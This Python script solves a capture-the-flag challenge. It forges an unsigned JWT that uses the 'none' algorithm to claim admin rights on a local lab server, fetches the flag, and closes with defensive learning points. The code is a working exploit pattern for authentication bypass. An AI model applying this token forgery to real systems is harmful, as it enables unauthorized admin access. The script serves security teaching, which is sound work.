#!/usr/bin/env python3
"""
Token Time Travel - Solution Script
Demonstrates the JWT "none" algorithm attack
"""

import base64
import json
import requests
import sys

# Configuration
BASE_URL = "http://localhost:8088"

def print_banner():
    """Print the solution banner"""
    print("=" * 60)
    print("🎯 Token Time Travel - Solution Script")
    print("=" * 60)
    print()

def login(username="hacker"):
    """Step 1: Login to get initial user token"""
    print(f"[1] Logging in as '{username}'...")
    
    response = requests.post(
        f"{BASE_URL}/api/login",
        json={"username": username}
    )
    
    if response.status_code != 200:
        print(f"❌ Login failed: {response.text}")
        sys.exit(1)
    
    data = response.json()
    token = data.get("token")
    
    print(f"✓ Received user token")
    print(f"  Token: {token[:50]}...")
    print()
    
    return token

def decode_token(token):
    """Step 2: Decode and analyze the token"""
    print("[2] Decoding original token...")
    
    parts = token.split('.')
    
    # Decode header
    header_b64 = parts[0] + '=='  # Add padding
    header = json.loads(base64.urlsafe_b64decode(header_b64))
    
    # Decode payload
    payload_b64 = parts[1] + '=='
    payload = json.loads(base64.urlsafe_b64decode(payload_b64))
    
    print("✓ Token decoded successfully")
    print(f"  Header: {json.dumps(header, indent=2)}")
    print(f"  Payload: {json.dumps(payload, indent=2)}")
    print()
    
    return header, payload

def forge_token():
    """Step 3: Create forged admin token"""
    print("[3] Forging admin token with 'none' algorithm...")
    
    # New header with "none" algorithm
    new_header = {
        "alg": "none",
        "typ": "JWT"
    }
    
    # New payload with admin privileges
    new_payload = {
        "username": "admin",
        "role": "admin",
        "iat": 1698011000,
        "exp": 9999999999,  # Far future
        "nbf": 1698011000
    }
    
    # Encode header (Base64URL without padding)
    header_json = json.dumps(new_header, separators=(',', ':'))
    header_encoded = base64.urlsafe_b64encode(
        header_json.encode()
    ).rstrip(b'=').decode()
    
    # Encode payload (Base64URL without padding)
    payload_json = json.dumps(new_payload, separators=(',', ':'))
    payload_encoded = base64.urlsafe_b64encode(
        payload_json.encode()
    ).rstrip(b'=').decode()
    
    # Create new token (header.payload. - note the trailing dot!)
    forged_token = f"{header_encoded}.{payload_encoded}."
    
    print("✓ Forged token created")
    print(f"  New Header: {json.dumps(new_header, indent=2)}")
    print(f"  New Payload: {json.dumps(new_payload, indent=2)}")
    print(f"  Forged Token: {forged_token}")
    print()
    
    return forged_token

def get_flag(token):
    """Step 4: Use forged token to get the flag"""
    print("[4] Accessing admin endpoint with forged token...")
    
    response = requests.get(
        f"{BASE_URL}/api/admin",
        headers={"Authorization": f"Bearer {token}"}
    )
    
    if response.status_code != 200:
        print(f"❌ Admin access failed: {response.text}")
        sys.exit(1)
    
    data = response.json()
    
    print("✓ Admin access granted!")
    print(f"  Message: {data.get('message')}")
    print()
    print("=" * 60)
    print(f"🚩 FLAG: {data.get('flag')}")
    print("=" * 60)
    print()
    
    return data.get('flag')

def main():
    """Main execution flow"""
    print_banner()
    
    # Step 1: Login
    original_token = login()
    
    # Step 2: Decode original token (optional, for educational purposes)
    decode_token(original_token)
    
    # Step 3: Forge admin token
    forged_token = forge_token()
    
    # Step 4: Get flag
    flag = get_flag(forged_token)
    
    # Summary
    print("Summary:")
    print("-" * 60)
    print("✓ Exploited JWT 'none' algorithm vulnerability")
    print("✓ Bypassed signature verification")
    print("✓ Escalated privileges from user to admin")
    print("✓ Retrieved the flag successfully")
    print()
    print("Learning Points:")
    print("  • JWT tokens can be manipulated if signature verification is weak")
    print("  • The 'none' algorithm should NEVER be accepted in production")
    print("  • Always use algorithm whitelisting, not blacklisting")
    print("  • Verify tokens thoroughly before trusting claims")
    print()

if __name__ == "__main__":
    try:
        main()
    except requests.exceptions.ConnectionError:
        print(f"❌ Error: Could not connect to {BASE_URL}")
        print("Make sure the challenge is running (./run.sh)")
        sys.exit(1)
    except KeyboardInterrupt:
        print("\n\n⚠️  Interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"❌ Unexpected error: {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)
